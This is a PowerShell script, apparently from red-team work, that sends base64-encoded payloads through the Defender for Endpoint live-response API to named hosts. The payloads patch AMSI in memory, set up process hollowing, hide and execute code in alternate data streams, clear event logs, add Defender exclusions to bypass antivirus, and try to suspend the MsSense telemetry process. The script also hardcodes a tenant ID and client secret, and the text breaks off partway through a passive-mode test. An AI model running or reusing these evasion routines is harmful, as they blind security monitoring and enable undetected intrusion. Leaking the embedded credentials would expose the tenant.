$ErrorActionPreference = 'Continue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

# ============================================================
# ITER14B: Fixup — Token Refresh + P4-P6 Re-run + In-Memory Persistence
# Fixes: UIntPtr cast, token expiry, adds new in-memory tests
# ============================================================
Write-Output "=== ITER14B FIXUP ==="
Write-Output "START: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"

# Auth
$tenantId = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$appId = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$secret = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'

$script:tokenAcquiredAt = $null
$script:headers = $null

function Refresh-Token {
    $body = @{
        grant_type    = 'client_credentials'
        client_id     = $appId
        client_secret = $secret
        scope         = 'https://api.securitycenter.microsoft.com/.default'
    }
    $tok = Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tenantId/oauth2/v2.0/token" -Method POST -Body $body
    $script:headers = @{ Authorization = "Bearer $($tok.access_token)" }
    $script:tokenAcquiredAt = Get-Date
    Write-Output "TOKEN_REFRESH: $(Get-Date -Format 'HH:mm:ss') (valid ~65min)"
}

function Ensure-Token {
    if (-not $script:tokenAcquiredAt -or ((Get-Date) - $script:tokenAcquiredAt).TotalMinutes -gt 50) {
        Refresh-Token
    }
}

Refresh-Token

$ws2 = 'b0b5282ec14e5f05707d6c3154050610777bcbde'
$ws4 = '0eb5275e814daed7bd60d139a48e9fed6bc61d56'
$fs1 = '9f0a2563915460ec5ac4fe6e6fc3a7ae0e81cc8a'
$machineNames = @{ $ws2 = 'ws2'; $ws4 = 'ws4'; $fs1 = 'fs1' }

$results = @{}

# ============================================================
# Helper Functions (with token refresh)
# ============================================================
function Cancel-ActiveSessions($machineId) {
    Ensure-Token
    try {
        $acts = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions?`$filter=machineId eq '$machineId' and status eq 'InProgress'" -Headers $script:headers -Method GET
        foreach ($a in $acts.value) {
            try { Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$($a.id)/cancel" -Headers $script:headers -Method POST -Body '{"Comment":"cleanup"}' -ContentType 'application/json' | Out-Null } catch {}
        }
    } catch {}
}

function Submit-LR($machineId, $scriptName, $args_val, $comment, $timeoutSec) {
    Ensure-Token
    $commentVal = if ($comment) { $comment } else { "iter14b" }
    $waitMax = if ($timeoutSec) { $timeoutSec } else { 180 }
    $cmd = @{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = $scriptName }) }
    if ($args_val) { $cmd.params += @{ key = 'Args'; value = $args_val } }
    $body = @{ Commands = @($cmd); Comment = $commentVal }
    $jsonBody = $body | ConvertTo-Json -Depth 5
    for ($attempt = 1; $attempt -le 5; $attempt++) {
        Ensure-Token
        try {
            $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$machineId/runliveresponse" `
                -Headers $script:headers -Method POST -Body $jsonBody -ContentType 'application/json'
            return @{ Success = $true; Response = $resp; Error = $null }
        } catch {
            $errBody = $null
            try { $stream = $_.Exception.Response.GetResponseStream(); $reader = New-Object System.IO.StreamReader($stream); $errBody = $reader.ReadToEnd() } catch {}
            $errMsg = "$($_.Exception.Message) BODY=$errBody"
            if ($errBody -match 'ActiveRequestAlreadyExists') {
                Cancel-ActiveSessions $machineId
                $backoff = [math]::Pow(2, $attempt) * 10
                Write-Output "  [RETRY $attempt] ActiveRequest -- cancelling, wait ${backoff}s..."
                Start-Sleep -Seconds $backoff
            } elseif ($errBody -match '429' -or $_.Exception.Message -match '429') {
                $backoff = [math]::Pow(2, $attempt) * 15
                Write-Output "  [RATE_LIMIT] 429 -- waiting ${backoff}s..."
                Start-Sleep -Seconds $backoff
            } elseif ($errBody -match 'Unauthorized' -or $_.Exception.Message -match '401') {
                Write-Output "  [TOKEN_EXPIRED] Refreshing..."
                $script:tokenAcquiredAt = $null
                Ensure-Token
            } else {
                return @{ Success = $false; Response = $null; Error = $errMsg }
            }
        }
    }
    return @{ Success = $false; Response = $null; Error = "MAX_RETRIES_EXHAUSTED" }
}

function Wait-LRResult($actionId, $timeoutSec) {
    $deadline = (Get-Date).AddSeconds($timeoutSec)
    while ((Get-Date) -lt $deadline) {
        Ensure-Token
        try {
            $st = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$actionId" -Headers $script:headers -Method GET
            if ($st.status -in @('Succeeded','Failed','Cancelled','TimeOut')) { return @{ status = $st.status; id = $actionId } }
        } catch {
            if ($_.Exception.Message -match '401') {
                $script:tokenAcquiredAt = $null
                Ensure-Token
            }
        }
        Start-Sleep -Seconds 8
    }
    return @{ status = 'TIMEOUT'; id = $actionId }
}

function Get-LROutput($actionId) {
    Ensure-Token
    try {
        $dl = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$actionId/GetLiveResponseResultDownloadLink(index=0)" `
            -Headers $script:headers -Method GET
        $raw = Invoke-RestMethod -Uri $dl.value -Method GET
        $out = if ($raw.PSObject.Properties['script_output']) { $raw.script_output } else { $raw | Out-String }
        return $out -replace '\x00',''
    } catch {
        return "GET_OUTPUT_FAIL: $($_.Exception.Message)"
    }
}

function Run-Test($testName, $machineId, $scriptName, $args_val, $timeoutSec) {
    Ensure-Token
    $wait = if ($timeoutSec) { $timeoutSec } else { 180 }
    Write-Output "[$testName] Starting on $($machineNames[$machineId])..."
    $sub = Submit-LR -machineId $machineId -scriptName $scriptName -args_val $args_val -comment "iter14b_$testName" -timeoutSec $wait
    if (-not $sub.Success) {
        $results[$testName] = @{ Status = 'SUBMIT_FAIL'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $sub.Error }
        Write-Output "[$testName] SUBMIT_FAIL: $($sub.Error)"
        return
    }
    $actionId = $sub.Response.id
    Write-Output "[$testName] ActionId=$actionId -- waiting (max ${wait}s)..."
    $final = Wait-LRResult -actionId $actionId -timeoutSec $wait
    $output = Get-LROutput -actionId $actionId
    $results[$testName] = @{ Status = $final.status; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $output }
    Write-Output "[$testName] $($final.status) at $(Get-Date -Format 'HH:mm:ss')"
}

function Run-AH($testName, $kql) {
    Ensure-Token
    Write-Output "[$testName] Running AH query..."
    try {
        $body = @{ Query = $kql } | ConvertTo-Json
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" `
            -Headers $script:headers -Method POST -Body $body -ContentType 'application/json'
        $rows = if ($resp.Results) { $resp.Results.Count } else { 0 }
        $output = "Rows=$rows`n"
        foreach ($row in ($resp.Results | Select-Object -First 15)) {
            $output += "  $($row | ConvertTo-Json -Compress)`n"
        }
        $results[$testName] = @{ Status = 'Succeeded'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $output }
        Write-Output "[$testName] Rows=$rows"
    } catch {
        if ($_.Exception.Message -match '401') {
            $script:tokenAcquiredAt = $null
            Ensure-Token
            # Retry once
            try {
                $body = @{ Query = $kql } | ConvertTo-Json
                $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" `
                    -Headers $script:headers -Method POST -Body $body -ContentType 'application/json'
                $rows = if ($resp.Results) { $resp.Results.Count } else { 0 }
                $output = "Rows=$rows`n"
                foreach ($row in ($resp.Results | Select-Object -First 15)) { $output += "  $($row | ConvertTo-Json -Compress)`n" }
                $results[$testName] = @{ Status = 'Succeeded'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $output }
                Write-Output "[$testName] Rows=$rows (retry)"
                return
            } catch {}
        }
        $results[$testName] = @{ Status = 'FAIL'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $_.Exception.Message }
        Write-Output "[$testName] FAIL: $($_.Exception.Message)"
    }
}

function Submit-Raw-API($testName, $machineId, $jsonBody) {
    Ensure-Token
    Write-Output "[$testName] Sending raw API call..."
    try {
        $resp = Invoke-WebRequest -Uri "https://api.securitycenter.microsoft.com/api/machines/$machineId/runliveresponse" `
            -Headers $script:headers -Method POST -Body $jsonBody -ContentType 'application/json' -UseBasicParsing
        $results[$testName] = @{ Status = "HTTP_$($resp.StatusCode)"; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $resp.Content.Substring(0, [Math]::Min(500, $resp.Content.Length)) }
        Write-Output "[$testName] HTTP $($resp.StatusCode)"
        try {
            $parsed = $resp.Content | ConvertFrom-Json
            if ($parsed.id) {
                Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$($parsed.id)/cancel" -Headers $script:headers -Method POST -Body '{"Comment":"iter14b_cancel"}' -ContentType 'application/json' | Out-Null
            }
        } catch {}
    } catch {
        $errBody = ""
        try { $stream = $_.Exception.Response.GetResponseStream(); $reader = New-Object System.IO.StreamReader($stream); $errBody = $reader.ReadToEnd() } catch {}
        $statusCode = 0
        try { $statusCode = [int]$_.Exception.Response.StatusCode } catch {}
        $results[$testName] = @{ Status = "HTTP_$statusCode"; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = "$errBody" }
        Write-Output "[$testName] HTTP $statusCode -- $($errBody.Substring(0, [Math]::Min(200, $errBody.Length)))"
    }
}

function Encode-B64($code) {
    [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($code))
}

$libUrl = "https://api.securitycenter.microsoft.com/api/libraryfiles"

# ============================================================
# PHASE 0: CLEANUP
# ============================================================
Write-Output "`n=== PHASE 0: CLEANUP ==="
Cancel-ActiveSessions $ws2
Cancel-ActiveSessions $ws4
Cancel-ActiveSessions $fs1
Start-Sleep -Seconds 10
Write-Output "PHASE 0 COMPLETE"

# ============================================================
# PHASE 4: GAP-FILLING (re-run with UIntPtr fix)
# ============================================================
Write-Output "`n=== PHASE 4: GAP-FILLING (FIXED) ==="

# P4_A1: M10 Reflection REAL code execution (with UIntPtr fix)
$reflection_real = Encode-B64 @'
$out = "=== M10 REFLECTION REAL CODE ===`n"
try {
    $w = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
"@ -Name "K32_4A1" -Namespace "Win32_4A1b" -PassThru
    $h = $w::GetModuleHandle("amsi.dll"); $a = $w::GetProcAddress($h, "AmsiScanBuffer")
    $old = 0; $w::VirtualProtect($a, [UIntPtr]::new(6), 0x40, [ref]$old) | Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $a, 6)
    $out += "  AMSI=PATCHED`n"
} catch { $out += "  AMSI=FAIL $_`n" }

# Compile C# assembly in-memory that calls Win32 API
$csharp = @"
using System;
using System.Runtime.InteropServices;
public class ReflTest14b {
    [DllImport("kernel32.dll")] public static extern uint GetCurrentProcessId();
    [DllImport("kernel32.dll")] public static extern uint GetCurrentThreadId();
    [DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
    public static string Execute() {
        var ntdll = GetModuleHandle("ntdll.dll");
        return string.Format("PID={0} TID={1} NTDLL=0x{2:X} REFLECTION_REAL=TRUE", GetCurrentProcessId(), GetCurrentThreadId(), ntdll.ToInt64());
    }
}
"@
try {
    $asm = Add-Type -TypeDefinition $csharp -PassThru
    $result = [ReflTest14b]::Execute()
    $out += "  RESULT: $result`n"
    $out += "  STATUS=SUCCESS`n"
} catch {
    $out += "  STATUS=FAIL $_`n"
}
Write-Output $out
'@
Run-Test "P4_A1_REFLECTION_REAL" $ws2 "st3_b64exec.ps1" $reflection_real 240
Start-Sleep -Seconds 15

# P4_A3: Args boundary mapping (API-only)
Write-Output "`n--- P4_A3: ARGS BOUNDARY MAPPING ---"
foreach ($sizeKB in @(30, 31, 32, 33, 34)) {
    Ensure-Token
    $testPayload = "A" * ($sizeKB * 1024)
    $testBody = @{
        Commands = @(@{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = 'st3_b64exec.ps1' }, @{ key = 'Args'; value = $testPayload }) })
        Comment = "iter14b_boundary_${sizeKB}KB"
    } | ConvertTo-Json -Depth 5
    Submit-Raw-API "P4_A3_BOUNDARY_${sizeKB}KB" $ws2 $testBody
    Start-Sleep -Seconds 8
}
# CRITICAL FIX: boundary tests leave active sessions — cancel them all before next LR test
Write-Output "[P4_A3] Cancelling active sessions after boundary tests..."
Cancel-ActiveSessions $ws2
Start-Sleep -Seconds 30
Cancel-ActiveSessions $ws2
Start-Sleep -Seconds 15

# P4_A4: Process Hollowing fix (STARTUPINFOW struct)
$hollowing_fix = Encode-B64 @'
$out = "=== PROCESS HOLLOWING FIX ===`n"
try {
    $w = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
"@ -Name "K32_4A4" -Namespace "Win32_4A4b" -PassThru
    $h = $w::GetModuleHandle("amsi.dll"); $a = $w::GetProcAddress($h, "AmsiScanBuffer")
    $old = 0; $w::VirtualProtect($a, [UIntPtr]::new(6), 0x40, [ref]$old) | Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $a, 6)
    $out += "  AMSI=PATCHED`n"
} catch { $out += "  AMSI=FAIL $_`n" }

# CreateProcessW with STARTUPINFOW correct struct via C#
$csharp = @"
using System;
using System.Runtime.InteropServices;

public class ProcHollow14b {
    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    public struct STARTUPINFOW {
        public int cb;
        public string lpReserved;
        public string lpDesktop;
        public string lpTitle;
        public int dwX, dwY, dwXSize, dwYSize;
        public int dwXCountChars, dwYCountChars;
        public int dwFillAttribute;
        public int dwFlags;
        public short wShowWindow;
        public short cbReserved2;
        public IntPtr lpReserved2;
        public IntPtr hStdInput, hStdOutput, hStdError;
    }

    [StructLayout(LayoutKind.Sequential)]
    public struct PROCESS_INFORMATION {
        public IntPtr hProcess;
        public IntPtr hThread;
        public int dwProcessId;
        public int dwThreadId;
    }

    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    public static extern bool CreateProcessW(
        string lpApplicationName, string lpCommandLine,
        IntPtr lpProcessAttributes, IntPtr lpThreadAttributes,
        bool bInheritHandles, uint dwCreationFlags,
        IntPtr lpEnvironment, string lpCurrentDirectory,
        ref STARTUPINFOW lpStartupInfo, out PROCESS_INFORMATION lpProcessInformation);

    [DllImport("kernel32.dll")] public static extern bool TerminateProcess(IntPtr h, uint c);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
    [DllImport("kernel32.dll")] public static extern int ResumeThread(IntPtr h);
    [DllImport("ntdll.dll")] public static extern int NtQueryInformationProcess(IntPtr h, int c, byte[] buf, int len, out int ret);

    public static string Execute() {
        var si = new STARTUPINFOW();
        si.cb = Marshal.SizeOf(typeof(STARTUPINFOW));
        PROCESS_INFORMATION pi;

        // CREATE_SUSPENDED = 0x4
        bool ok = CreateProcessW(
            @"C:\Windows\System32\notepad.exe", null,
            IntPtr.Zero, IntPtr.Zero, false, 0x4,
            IntPtr.Zero, null, ref si, out pi);

        if (!ok) {
            int err = Marshal.GetLastWin32Error();
            return string.Format("CreateProcess FAIL err={0}", err);
        }

        string result = string.Format("CreateProcess OK PID={0} TID={1} hProc=0x{2:X} hThread=0x{3:X}",
            pi.dwProcessId, pi.dwThreadId, pi.hProcess.ToInt64(), pi.hThread.ToInt64());

        // Query PEB base
        byte[] pbi = new byte[48];
        int retLen;
        int ntStatus = NtQueryInformationProcess(pi.hProcess, 0, pbi, pbi.Length, out retLen);
        result += string.Format(" NtQuery=0x{0:X8}", ntStatus);
        if (ntStatus == 0) {
            long pebBase = BitConverter.ToInt64(pbi, 8);
            result += string.Format(" PEB=0x{0:X}", pebBase);
        }

        // Terminate (don't leave suspended notepad)
        TerminateProcess(pi.hProcess, 0);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
        result += " TERMINATED_OK";
        return result;
    }
}
"@

try {
    Add-Type -TypeDefinition $csharp -PassThru | Out-Null
    $result = [ProcHollow14b]::Execute()
    $out += "  $result`n"
    $out += "  STATUS=SUCCESS (process hollowing base achieved)`n"
} catch {
    $out += "  STATUS=FAIL $_`n"
}
Write-Output $out
'@
Run-Test "P4_A4_HOLLOWING_FIX" $ws2 "st3_b64exec.ps1" $hollowing_fix 300
Start-Sleep -Seconds 15

# P4_A5: ADS (Alternate Data Streams)
$ads_test = Encode-B64 @'
$out = "=== ADS (ALTERNATE DATA STREAMS) ===`n"
$testFile = "$env:TEMP\iter14b_ads.txt"
Set-Content -Path $testFile -Value "Visible content"
$out += "  VISIBLE: $(Test-Path $testFile) size=$((Get-Item $testFile).Length)`n"
try {
    Set-Content -Path "${testFile}:hidden" -Value "ADS_SECRET_$(whoami)_$(Get-Date -f s)"
    $adsContent = Get-Content -Path "${testFile}:hidden" -ErrorAction Stop
    $out += "  ADS_WRITE: SUCCESS`n"
    $out += "  ADS_READ: $adsContent`n"
    $dirR = cmd.exe /c "dir /r `"$testFile`"" 2>&1
    $out += "  DIR_R: $($dirR | Out-String)`n"
    Set-Content -Path "${testFile}:payload" -Value 'Write-Output "ADS_EXEC_OK_PID=$PID"'
    $adsPayload = Get-Content -Path "${testFile}:payload"
    $adsResult = IEX $adsPayload 2>&1
    $out += "  ADS_EXEC: $adsResult`n"
    # Store binary data in ADS
    [IO.File]::WriteAllBytes("${testFile}:binary", [byte[]](0x4D,0x5A,0x90,0x00,0x03,0x00,0x00,0x00))
    $binRead = [IO.File]::ReadAllBytes("${testFile}:binary")
    $out += "  ADS_BINARY: $(($binRead | % {'{0:X2}' -f $_}) -join '') (MZ header stored in ADS)`n"
} catch {
    $out += "  ADS=FAIL $_`n"
}
Remove-Item $testFile -Force -ErrorAction SilentlyContinue
Write-Output $out
'@
Run-Test "P4_A5_ADS" $ws2 "st3_b64exec.ps1" $ads_test
Start-Sleep -Seconds 15

# P4_A6: Event Log Manipulation
$eventlog_test = Encode-B64 @'
$out = "=== EVENT LOG MANIPULATION ===`n"
try {
    Write-EventLog -LogName Application -Source "Application" -EventId 31337 -Message "ITER14B_TEST:$(whoami)_$(hostname)" -EntryType Information
    $out += "  WRITE: SUCCESS id=31337`n"
    $evt = Get-EventLog -LogName Application -Newest 10 | Where-Object { $_.EventID -eq 31337 }
    $out += "  VERIFY: $(if($evt){'FOUND msg='+$evt[0].Message}else{'NOT_FOUND'})`n"
} catch { $out += "  WRITE: FAIL $_`n" }
try {
    $before = (Get-WinEvent -ListLog "HardwareEvents" -ErrorAction Stop).RecordCount
    wevtutil cl HardwareEvents 2>&1 | Out-Null
    $after = (Get-WinEvent -ListLog "HardwareEvents" -ErrorAction SilentlyContinue).RecordCount
    $out += "  CLEAR_HardwareEvents: before=$before after=$after`n"
} catch { $out += "  CLEAR: FAIL $_`n" }
try {
    $secLog = Get-WinEvent -ListLog "Security" -ErrorAction Stop
    $out += "  SECURITY_LOG: records=$($secLog.RecordCount) maxSize=$([math]::Round($secLog.MaximumSizeInBytes/1MB))MB`n"
    # Try clearing a minimal log
    wevtutil cl "Key Management Service" 2>&1 | Out-Null
    $out += "  CLEAR_KMS: $(if($?){'SUCCESS'}else{'FAIL'})`n"
} catch { $out += "  SECURITY: FAIL $_`n" }
Write-Output $out
'@
Run-Test "P4_A6_EVENTLOG" $ws2 "st3_b64exec.ps1" $eventlog_test
Start-Sleep -Seconds 15

# P4_A7: ETW Provider Manipulation
$etw_test = Encode-B64 @'
$out = "=== ETW PROVIDER MANIPULATION ===`n"
try {
    $sessions = logman query -ets 2>&1
    $defenderSessions = @()
    foreach ($line in $sessions) {
        if ("$line" -match '(Sense|Defender|Threat|MDE|ATP|DiagTrack|Autologger|AMSI|Antimalware)') {
            $defenderSessions += "$line"
        }
    }
    $out += "  TOTAL_ETW_SESSIONS: $(($sessions | Where-Object {$_ -match 'Data Collector'}).Count)`n"
    $out += "  MDE_RELATED($($defenderSessions.Count)):`n"
    foreach ($s in $defenderSessions | Select-Object -First 15) { $out += "    $s`n" }
} catch { $out += "  LIST: FAIL $_`n" }
# Query Defender-specific trace details
foreach ($trace in @('DiagTrack-Listener','SenseIR-ETW')) {
    $detail = logman query "$trace" -ets 2>&1
    $out += "  TRACE($trace): $($detail | Select-Object -First 3 | Out-String)`n"
}
# List providers
$providers = logman query providers 2>&1
$mdeProviders = $providers | Where-Object { "$_" -match '(Defender|Sense|ATP|MDE|Threat-Intel|AMSI)' }
$out += "  MDE_PROVIDERS($($mdeProviders.Count)):`n"
foreach ($p in $mdeProviders | Select-Object -First 10) { $out += "    $p`n" }
Write-Output $out
'@
Run-Test "P4_A7_ETW" $ws2 "st3_b64exec.ps1" $etw_test
Start-Sleep -Seconds 15

# P4_A8: Full AV Bypass Chain on ws4
$av_bypass_ws4 = Encode-B64 @'
$out = "=== FULL AV BYPASS CHAIN (ws4) ===`n"
$rtBefore = (Get-MpComputerStatus).RealTimeProtectionEnabled
$out += "  RT_BEFORE: $rtBefore`n"
try {
    Add-MpPreference -ExclusionPath "C:\Temp" -ErrorAction Stop
    Add-MpPreference -ExclusionProcess "powershell.exe" -ErrorAction Stop
    $out += "  EXCLUSIONS: ADDED`n"
} catch { $out += "  EXCLUSIONS: FAIL $_`n" }
if (!(Test-Path "C:\Temp")) { New-Item -ItemType Directory -Path "C:\Temp" -Force | Out-Null }
try {
    $eicar = 'X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'
    Set-Content -Path "C:\Temp\iter14b_eicar.txt" -Value $eicar -Force
    Start-Sleep -Seconds 3
    $exists = Test-Path "C:\Temp\iter14b_eicar.txt"
    $out += "  EICAR: exists=$exists`n"
    if ($exists) { $out += "  *** EICAR SURVIVED WITH RT=$rtBefore (exclusion bypass confirmed) ***`n" }
} catch { $out += "  EICAR: FAIL $_`n" }
try {
    $threats = Get-MpThreatDetection | Where-Object { $_.Resources -match 'iter14b' }
    $out += "  THREATS: $($threats.Count)`n"
} catch {}
Remove-Item "C:\Temp\iter14b_eicar.txt" -Force -ErrorAction SilentlyContinue
try {
    Remove-MpPreference -ExclusionPath "C:\Temp" -ErrorAction SilentlyContinue
    Remove-MpPreference -ExclusionProcess "powershell.exe" -ErrorAction SilentlyContinue
    $out += "  EXCLUSIONS: REMOVED`n"
} catch {}
Write-Output $out
'@
Run-Test "P4_A8_AV_BYPASS_WS4" $ws4 "st3_b64exec.ps1" $av_bypass_ws4 240
Start-Sleep -Seconds 15

Write-Output "PHASE 4 COMPLETE: $(Get-Date -Format 'HH:mm:ss')"

# ============================================================
# PHASE 5: AH OPSEC AUDIT (re-run)
# ============================================================
Write-Output "`n=== PHASE 5: AH OPSEC AUDIT ==="

Run-AH "P5_A1_PROCESS_TREE" @"
DeviceProcessEvents
| where Timestamp > ago(4h)
| where InitiatingProcessFileName =~ "SenseIR.exe"
| summarize count() by DeviceName, FileName, ProcessCommandLine=substring(ProcessCommandLine, 0, 120)
| order by count_ desc
| take 30
"@
Start-Sleep -Seconds 5

Run-AH "P5_A2_SECURITY_EVENTS" @"
DeviceEvents
| where Timestamp > ago(4h)
| where ActionType in ("NtAllocateVirtualMemory","ProcessPrimaryTokenModified","NamedPipeEvent","PowerShellCommand","WmiBindEventFilter","CreateRemoteThreadApiCall","TamperingAttempt","AntivirusDetection")
| summarize count() by DeviceName, ActionType
| order by count_ desc
"@
Start-Sleep -Seconds 5

Run-AH "P5_A3_FILE_ACTIVITY" @"
DeviceFileEvents
| where Timestamp > ago(4h)
| where InitiatingProcessFileName in ("powershell.exe","cmd.exe","svchost.exe")
| where FolderPath !contains "PSScriptOutputs"
| summarize count() by DeviceName, ActionType, FolderPath=substring(FolderPath, 0, 80)
| order by count_ desc
| take 20
"@
Start-Sleep -Seconds 5

Run-AH "P5_A4_REGISTRY_ACTIVITY" @"
DeviceRegistryEvents
| where Timestamp > ago(4h)
| where InitiatingProcessFileName == "powershell.exe"
| summarize count() by DeviceName, ActionType, RegistryKey=substring(RegistryKey, 0, 80)
| order by count_ desc
| take 20
"@
Start-Sleep -Seconds 5

Run-AH "P5_A5_ALERTS" @"
AlertInfo
| where Timestamp > ago(4h)
| join kind=leftouter AlertEvidence on AlertId
| project Timestamp, Title, Category, Severity, AttackTechniques, DeviceName
| order by Timestamp desc
| take 30
"@
Start-Sleep -Seconds 5

# Additional AH: injection events
Run-AH "P5_A6_INJECTION_EVENTS" @"
DeviceEvents
| where Timestamp > ago(4h)
| where ActionType in ("CreateRemoteThreadApiCall","NtAllocateVirtualMemory","QueueUserApcRemoteApiCall","NtMapViewOfSectionRemoteApiCall")
| project Timestamp, DeviceName, ActionType, InitiatingProcessFileName, FileName, ProcessCommandLine=substring(ProcessCommandLine,0,80)
| order by Timestamp desc
| take 20
"@
Start-Sleep -Seconds 5

# Additional AH: AMSI events from our patches
Run-AH "P5_A7_AMSI_EVENTS" @"
DeviceEvents
| where Timestamp > ago(4h)
| where ActionType == "AmsiDetection" or ActionType contains "Amsi" or ActionType contains "Tamper"
| project Timestamp, DeviceName, ActionType, FileName, AdditionalFields=substring(AdditionalFields,0,200)
| order by Timestamp desc
| take 20
"@
Start-Sleep -Seconds 5

Write-Output "PHASE 5 COMPLETE: $(Get-Date -Format 'HH:mm:ss')"

# ============================================================
# PHASE 6: LaraC2-DERIVED ADVANCED TESTS (re-run with UIntPtr fix)
# ============================================================
Write-Output "`n=== PHASE 6: LaraC2-DERIVED ADVANCED ==="

# P6_A1: MsSense suspension
$mssense_suspend = Encode-B64 @'
$out = "=== MSSENSE SUSPENSION ATTEMPT ===`n"
$mssense = Get-Process -Name MsSense -ErrorAction SilentlyContinue
if (-not $mssense) { $out += "  MsSense NOT FOUND`n"; Write-Output $out; return }
$out += "  MsSense: PID=$($mssense.Id) WS=$([math]::Round($mssense.WorkingSet64/1MB,1))MB`n"
try {
    $w = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
"@ -Name "K32_6A1b" -Namespace "Win32_6A1b" -PassThru
    $h = $w::GetModuleHandle("amsi.dll"); $a = $w::GetProcAddress($h, "AmsiScanBuffer")
    $old = 0; $w::VirtualProtect($a, [UIntPtr]::new(6), 0x40, [ref]$old) | Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $a, 6)
    $out += "  AMSI=PATCHED`n"

    $nt = Add-Type -MemberDefinition @"
[DllImport("ntdll.dll")] public static extern int NtSuspendProcess(IntPtr h);
[DllImport("ntdll.dll")] public static extern int NtResumeProcess(IntPtr h);
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int p);
[DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
"@ -Name "NT_6A1b" -Namespace "Win32_NT_6A1b" -PassThru

    # Try SUSPEND_RESUME (0x0800) on MsSense
    $hMs = $nt::OpenProcess(0x0800, $false, $mssense.Id)
    $err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
    if ($hMs -eq [IntPtr]::Zero) {
        $out += "  OPEN(SUSPEND_RESUME): DENIED err=$err`n"
        $hQ = $nt::OpenProcess(0x1000, $false, $mssense.Id)
        $out += "  OPEN(QUERY_LIMITED): $(if($hQ -ne [IntPtr]::Zero){'GRANTED'}else{'DENIED'})`n"
        if ($hQ -ne [IntPtr]::Zero) { $nt::CloseHandle($hQ) | Out-Null }
    } else {
        $out += "  OPEN(SUSPEND_RESUME): GRANTED handle=$hMs`n"
        $ntStatus = $nt::NtSuspendProcess($hMs)
        $out += "  NtSuspendProcess: NTSTATUS=0x$($ntStatus.ToString('X8'))`n"
        if ($ntStatus -eq 0) {
            $out += "  *** MSSENSE SUSPENDED — TELEMETRY FROZEN ***`n"
            Start-Sleep -Seconds 2
            $resumeStatus = $nt::NtResumeProcess($hMs)
            $out += "  NtResumeProcess: NTSTATUS=0x$($resumeStatus.ToString('X8'))`n"
        }
        $nt::CloseHandle($hMs) | Out-Null
    }
    # Also test TERMINATE access on MsSense
    $hTerm = $nt::OpenProcess(0x0001, $false, $mssense.Id)
    $out += "  OPEN(TERMINATE): $(if($hTerm -ne [IntPtr]::Zero){'GRANTED'}else{'DENIED err='+[System.Runtime.InteropServices.Marshal]::GetLastWin32Error()})`n"
    if ($hTerm -ne [IntPtr]::Zero) { $nt::CloseHandle($hTerm) | Out-Null }
} catch { $out += "  EXCEPTION: $_`n" }
Write-Output $out
'@
Run-Test "P6_A1_MSSENSE_SUSPEND" $ws2 "st3_b64exec.ps1" $mssense_suspend 240
Start-Sleep -Seconds 15

# P6_A2: ForceDefenderPassiveMode
$passive_mode = Encode-B64 @'
$out = "=== FORCE DEFENDER PASSIVE MODE ===`n"
$regPath = "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender"
try {
    $current = Get-ItemProperty $regPath -Name "ForceDefenderPassiveMode" -ErrorAction SilentlyContinue
    $out += "  CURRENT: ForceDefenderPassiveMode=$($current.ForceDefenderPassiveMode)`n"
} catch { $out += "  CURRENT: NOT_SET`n" }
try {
